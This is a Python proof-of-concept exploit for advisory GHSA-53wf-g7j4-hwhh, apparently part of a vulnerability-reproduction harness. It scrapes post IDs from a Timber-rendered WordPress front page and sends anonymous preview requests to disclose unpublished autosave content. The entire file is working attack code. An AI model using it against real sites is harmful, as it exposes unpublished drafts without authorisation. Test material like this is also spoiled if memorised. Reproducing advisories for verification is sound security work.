#!/usr/bin/env python3
"""Proof for GHSA-53wf-g7j4-hwhh.

Timber 2.x before 2.5.2 applies the latest autosave of a post to the post data
whenever a request carries ``preview`` and a matching ``preview_id``, without
checking a preview nonce or the ``edit_post`` capability.  This proof reads the
blog front page (rendered through Timber), collects the post IDs linked there
and requests the listing again with ``?preview=1&preview_id=<id>``.  If the
autosave content is disclosed, the unpublished marker planted in the autosave
appears in the anonymous response.

Usage: python3 -I poc.py <host> <port>
Exit codes: 0 vulnerable (prints ONEDAY-PROOF), 1 not vulnerable, 2 error.
"""

import re
import sys
import urllib.error
import urllib.request

# Planted only in the autosave revision of the lab post (never in the published
# post, never sent in a request).
AUTOSAVE_MARKER = "TIMBER-AUTOSAVE-SECRET-4f8c2a71d9"
SITE_MARKER = "Timber Lab"
POST_LINK_RE = re.compile(r'href="[^"]*\?p=(\d+)"')


def fetch(url: str, timeout: float = 20.0):
    request = urllib.request.Request(url, headers={"User-Agent": "oneday-poc/1.0"})
    with urllib.request.urlopen(request, timeout=timeout) as response:
        return response.status, response.read().decode("utf-8", "replace")


def main() -> int:
    if len(sys.argv) != 3:
        print("usage: poc.py <host> <port>", file=sys.stderr)
        return 2

    host, port = sys.argv[1], sys.argv[2]
    base = f"http://{host}:{port}"

    try:
        status, front = fetch(base + "/")
    except Exception as exc:  # connection refused, timeout, ...
        print(f"error: cannot fetch {base}/: {exc}", file=sys.stderr)
        return 2

    if status != 200:
        print(f"error: unexpected HTTP {status} from {base}/", file=sys.stderr)
        return 2

    if SITE_MARKER not in front:
        print(f"error: {base}/ does not look like the expected Timber lab site", file=sys.stderr)
        return 2

    post_ids = []
    for post_id in POST_LINK_RE.findall(front):
        if post_id not in post_ids:
            post_ids.append(post_id)

    if not post_ids:
        print(f"error: no post links found on {base}/", file=sys.stderr)
        return 2

    for post_id in post_ids:
        url = f"{base}/?preview=1&preview_id={post_id}"
        try:
            status, body = fetch(url)
        except urllib.error.HTTPError as exc:
            print(f"error: HTTP {exc.code} for {url}", file=sys.stderr)
            return 2
        except Exception as exc:
            print(f"error: cannot fetch {url}: {exc}", file=sys.stderr)
            return 2

        if status != 200:
            print(f"error: unexpected HTTP {status} for {url}", file=sys.stderr)
            return 2

        if AUTOSAVE_MARKER in body:
            print(
                "ONEDAY-PROOF: anonymous GET "
                f"{url} disclosed the unpublished autosave marker "
                f"{AUTOSAVE_MARKER} (post {post_id}); the published post does "
                "not contain it"
            )
            return 0

    print(
        "not vulnerable: preview parameters did not disclose the autosave marker",
        file=sys.stderr,
    )
    return 1


if __name__ == "__main__":
    sys.exit(main())
